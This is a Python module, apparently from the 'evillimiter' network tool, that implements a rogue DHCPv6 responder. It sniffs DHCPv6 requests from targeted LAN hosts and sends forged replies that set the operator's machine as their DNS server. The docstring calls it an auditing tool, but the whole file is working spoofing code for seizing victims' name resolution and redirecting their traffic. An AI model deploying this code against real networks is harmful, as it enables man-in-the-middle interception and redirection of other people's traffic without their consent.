import threading

import netifaces
from scapy.all import Ether, IPv6, UDP, sendp, AsyncSniffer  # pylint: disable=no-name-in-module
from scapy.layers.dhcp6 import (  # pylint: disable=no-name-in-module
    DHCP6_Solicit, DHCP6_Advertise, DHCP6_Request, DHCP6_Reply,
    DHCP6_InfoRequest, DHCP6_Renew, DHCP6_Rebind, DHCP6_Confirm,
    DHCP6OptClientId, DHCP6OptServerId, DHCP6OptDNSServers, DHCP6OptDNSDomains,
    DUID_LL)

from evillimiter.console.io import IO


class DHCPv6Spoofer(object):
    """
    Rogue DHCPv6 responder — the IPv6 DNS-push counterpart to the ARP/NDP/DNS
    spoofers, for auditing IPv6 networks.

    It watches for DHCPv6 messages a *targeted* host sends to the all-servers
    multicast group and answers them, pushing our address as the recursive DNS
    server (DHCPv6 option 23). A client that then uses us for DNS falls under the
    same name-resolution control the `redirect` command already applies over
    IPv4/DNS-injection.

    Scope and caveats:
      * Targets are matched by MAC (the client's Ethernet source), so only hosts
        explicitly added are answered — never the whole segment.
      * It pushes DNS (and an optional domain search list); it does NOT hand out
        IPv6 addresses (stateful IA_NA), which keeps it from disrupting hosts
        that are not being audited.
      * It only bites clients that actually speak DHCPv6. Many IPv6 LANs are
        SLAAC-only (addresses/DNS via Router Advertisements), in which case there
        is no DHCPv6 traffic to answer and NDP + DNS injection do the work.
    """

    # client -> server messages are sent to UDP 547; replies go to the client on 546
    CLIENT_PORT = 546
    SERVER_PORT = 547

    def __init__(self, interface, our_mac, dns_ipv6=None, domains=None):
        self.interface = interface
        self.our_mac = our_mac
        self.dns_ipv6 = dns_ipv6            # resolved lazily from the interface if None
        self.domains = domains or []
        self.server_duid = DUID_LL(lladdr=our_mac)

        self._targets = {}                 # normalized mac -> host
        self._lock = threading.Lock()
        self._running = False
        self._sniffer = None

    # -- target management (mirrors the ARP/NDP spoofers) --------------------

    def add_target(self, host):
        with self._lock:
            self._targets[self._norm(host.mac)] = host

    def remove_target(self, host):
        with self._lock:
            self._targets.pop(self._norm(host.mac), None)

    # -- lifecycle -----------------------------------------------------------

    def start(self):
        """
        Start sniffing for DHCPv6 client messages. Returns False if we have no
        usable IPv6 address to advertise (nothing to push).
        """
        if self.dns_ipv6 is None:
            self.dns_ipv6 = self._our_ipv6()
        if self.dns_ipv6 is None:
            return False

        self._running = True
        try:
            self._sniffer = AsyncSniffer(
                iface=self.interface,
                filter='udp and dst port {}'.format(self.SERVER_PORT),
                prn=self._handle, store=False)
            self._sniffer.start()
        except Exception:
            self._running = False
            return False
        return True

    def stop(self):
        self._running = False
        if self._sniffer is not None:
            try:
                self._sniffer.stop()
            except Exception:
                pass
            self._sniffer = None

    # -- internals -----------------------------------------------------------

    @staticmethod
    def _norm(mac):
        return (mac or '').lower().replace('-', ':')

    def _our_ipv6(self):
        """Prefer a global/ULA address on the interface, else a link-local one."""
        try:
            addrs = netifaces.ifaddresses(self.interface).get(netifaces.AF_INET6, [])
        except (ValueError, KeyError):
            return None
        link_local = None
        for entry in addrs:
            addr = (entry.get('addr') or '').split('%')[0]
            if not addr:
                continue
            if addr.lower().startswith('fe80'):
                link_local = link_local or addr
            else:
                return addr          # routable (global/ULA) preferred
        return link_local

    def _handle(self, pkt):
        if not self._running:
            return
        try:
            if not pkt.haslayer(Ether) or not pkt.haslayer(IPv6):
                return
            src_mac = self._norm(pkt[Ether].src)
            with self._lock:
                if src_mac not in self._targets:
                    return

            request, reply_type = self._match_request(pkt)
            if request is None:
                return

            reply = self._build_reply(pkt, request, reply_type)
            if reply is not None:
                sendp(reply, verbose=0, iface=self.interface)
        except Exception:
            # best-effort: never let a malformed packet take the sniffer down
            return

    def _match_request(self, pkt):
        """Return (request_layer, reply_class) for a client message we answer."""
        if pkt.haslayer(DHCP6_Solicit):
            # rapid-commit clients want a Reply; otherwise an Advertise
            req = pkt[DHCP6_Solicit]
            reply_cls = DHCP6_Reply if req.haslayer('DHCP6OptRapidCommit') else DHCP6_Advertise
            return req, reply_cls
        for layer in (DHCP6_InfoRequest, DHCP6_Request, DHCP6_Renew,
                      DHCP6_Rebind, DHCP6_Confirm):
            if pkt.haslayer(layer):
                return pkt[layer], DHCP6_Reply
        return None, None

    def _build_reply(self, pkt, request, reply_cls):
        client_mac = pkt[Ether].src
        client_ll = pkt[IPv6].src
        trid = getattr(request, 'trid', 0)

        payload = reply_cls(trid=trid)
        payload /= DHCP6OptServerId(duid=self.server_duid)
        if pkt.haslayer(DHCP6OptClientId):
            payload /= DHCP6OptClientId(duid=pkt[DHCP6OptClientId].duid)
        payload /= DHCP6OptDNSServers(dnsservers=[self.dns_ipv6])
        if self.domains:
            payload /= DHCP6OptDNSDomains(dnsdomains=self.domains)

        return (Ether(src=self.our_mac, dst=client_mac) /
                IPv6(src=self.dns_ipv6, dst=client_ll) /
                UDP(sport=self.SERVER_PORT, dport=self.CLIENT_PORT) /
                payload)
